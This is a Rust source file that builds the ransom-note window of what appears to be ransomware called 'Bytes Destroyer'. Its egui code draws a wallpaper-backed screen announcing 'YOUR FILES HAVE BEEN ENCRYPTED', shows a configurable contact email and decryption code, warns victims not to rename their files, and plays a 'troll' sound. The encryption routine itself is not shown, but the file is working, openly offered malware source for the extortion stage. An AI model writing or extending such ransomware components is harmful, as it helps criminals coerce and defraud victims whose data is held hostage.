// src/gui/window.rs
use crate::gui::radio::play_troll_sound;
use eframe::egui;
use egui::{Color32, CornerRadius, Margin, Stroke, Visuals};

const PROGRAM_NAME: &str = match option_env!("NAME") {
    Some(v) => v,
    None => "Bytes Destroyer",
};
const CONTACT_EMAIL: &str = match option_env!("EMAIL") {
    Some(v) => v,
    None => "example@example.com",
};

fn wallpaper_bytes() -> &'static [u8] {
    include_bytes!("../../assets/wallpaper.png")
}

/// Read the image header (not the pixels) to get width/height.
fn wallpaper_dimensions() -> (u32, u32) {
    image::ImageReader::new(std::io::Cursor::new(wallpaper_bytes()))
        .with_guessed_format()
        .ok()
        .and_then(|r| r.into_dimensions().ok())
        .unwrap_or((800, 600))
}

pub struct GuiWindow {
    title: String,
    email: String,
    code: String,
    text_color: Color32,
}

impl GuiWindow {
    pub fn new(code: String, text_color: Color32) -> GuiWindow {
        GuiWindow {
            title: PROGRAM_NAME.to_string(),
            email: CONTACT_EMAIL.to_string(),
            code,
            text_color,
        }
    }

    pub fn play_music(&self) -> &Self {
        play_troll_sound();
        self
    }

    pub fn build_gui(&self) -> &Self {
        let title = self.title.clone();
        let email = self.email.clone();
        let code = self.code.clone();
        let text_color = self.text_color;

        // Window is exactly the wallpaper's size.
        let (w, h) = wallpaper_dimensions();

        let options = eframe::NativeOptions {
            viewport: egui::ViewportBuilder::default()
                .with_inner_size([w as f32, h as f32])
                .with_title(&title)
                .with_resizable(false)
                .with_clamp_size_to_monitor_size(true),
            ..Default::default()
        };

        let _ = eframe::run_native(
            &title.clone(),
            options,
            Box::new(move |cc| {
                egui_extras::install_image_loaders(&cc.egui_ctx);
                apply_theme(&cc.egui_ctx, text_color);
                Ok(Box::new(GuiApp { title, email, code, text_color }))
            }),
        );

        self
    }
}

fn apply_theme(ctx: &egui::Context, color: Color32) {
    let mut visuals = Visuals::dark();

    // Fully transparent so the wallpaper is the only background.
    visuals.panel_fill = Color32::TRANSPARENT;
    visuals.window_fill = Color32::TRANSPARENT;
    visuals.extreme_bg_color = Color32::TRANSPARENT;

    visuals.override_text_color = Some(color);
    visuals.widgets.noninteractive.bg_stroke = Stroke::new(1.0, color);
    visuals.widgets.noninteractive.fg_stroke = Stroke::new(1.0, color);
    visuals.widgets.inactive.fg_stroke = Stroke::new(1.0, color);
    visuals.widgets.hovered.fg_stroke = Stroke::new(1.5, color);
    visuals.widgets.active.fg_stroke = Stroke::new(1.5, color);
    visuals.selection.bg_fill = color.linear_multiply(0.4);
    visuals.selection.stroke = Stroke::new(1.0, color);

    ctx.set_visuals(visuals);
}

struct GuiApp {
    title: String,
    email: String,
    code: String,
    text_color: Color32,
}

impl eframe::App for GuiApp {
    fn ui(&mut self, ui: &mut egui::Ui, _frame: &mut eframe::Frame) {
        // --- Wallpaper: full window, 50% opacity ---
        let rect = ui.max_rect();
        egui::Image::from_bytes("bytes://wallpaper.png", wallpaper_bytes().to_vec())
            .tint(Color32::from_white_alpha(128)) // 0.5
            .fit_to_exact_size(rect.size())
            .paint_at(ui, rect);

        let color = self.text_color;
        let dim = color.linear_multiply(0.55);

        // --- Content: transparent frame so wallpaper shows through ---
        egui::CentralPanel::default()
            .frame(egui::Frame::NONE)
            .show_inside(ui, |ui| {
                // Push the card down a bit from the top.
                let pad = (ui.available_height() * 0.10).max(24.0);
                ui.add_space(pad);

                ui.vertical_centered(|ui| {
                    egui::Frame::default()
                        .fill(Color32::from_black_alpha(180))
                        .stroke(Stroke::new(1.0, color.linear_multiply(0.35)))
                        .corner_radius(CornerRadius::same(18))
                        .inner_margin(Margin::symmetric(40, 32))
                        .show(ui, |ui| {
                            ui.set_width(520.0);
                            ui.vertical_centered(|ui| {
                                // Title
                                ui.label(
                                    egui::RichText::new(&self.title)
                                        .size(38.0)
                                        .color(color)
                                        .strong(),
                                );

                                ui.add_space(6.0);

                                // Hero separator: short 80px line centered
                                let (sep_rect, _) = ui.allocate_exact_size(
                                    egui::vec2(80.0, 2.0),
                                    egui::Sense::hover(),
                                );
                                ui.painter().rect_filled(
                                    sep_rect,
                                    1.0,
                                    color.linear_multiply(0.5),
                                );

                                ui.add_space(22.0);

                                // Status
                                ui.label(
                                    egui::RichText::new("YOUR FILES HAVE BEEN ENCRYPTED")
                                        .size(15.0)
                                        .color(color)
                                        .strong(),
                                );

                                ui.add_space(32.0);

                                // Contact section
                                ui.label(
                                    egui::RichText::new("CONTACT")
                                        .size(11.0)
                                        .color(dim)
                                        .strong(),
                                );
                                ui.add_space(6.0);

                                egui::Frame::default()
                                    .fill(Color32::from_black_alpha(120))
                                    .stroke(Stroke::new(1.0, color.linear_multiply(0.3)))
                                    .corner_radius(CornerRadius::same(8))
                                    .inner_margin(Margin::symmetric(20, 12))
                                    .show(ui, |ui| {
                                        ui.add(
                                            egui::Label::new(
                                                egui::RichText::new(&self.email)
                                                    .size(16.0)
                                                    .color(color)
                                                    .monospace(),
                                            )
                                            .selectable(true),
                                        );
                                    });

                                ui.add_space(20.0);

                                // Decryption code section
                                ui.label(
                                    egui::RichText::new("DECRYPTION CODE")
                                        .size(11.0)
                                        .color(dim)
                                        .strong(),
                                );
                                ui.add_space(6.0);

                                egui::Frame::default()
                                    .fill(Color32::from_black_alpha(120))
                                    .stroke(Stroke::new(1.0, color.linear_multiply(0.3)))
                                    .corner_radius(CornerRadius::same(8))
                                    .inner_margin(Margin::symmetric(20, 12))
                                    .show(ui, |ui| {
                                        ui.add(
                                            egui::Label::new(
                                                egui::RichText::new(&self.code)
                                                    .size(17.0)
                                                    .color(color)
                                                    .monospace()
                                                    .strong(),
                                            )
                                            .selectable(true),
                                        );
                                    });

                                ui.add_space(28.0);

                                // Footer warnings
                                ui.label(
                                    egui::RichText::new("Do not modify or rename encrypted files.")
                                        .size(12.0)
                                        .color(dim)
                                        .italics(),
                                );
                                ui.add_space(4.0);
                                ui.label(
                                    egui::RichText::new("This may make recovery impossible.")
                                        .size(12.0)
                                        .color(dim)
                                        .italics(),
                                );
                            });
                        });
                });
            });
    }
}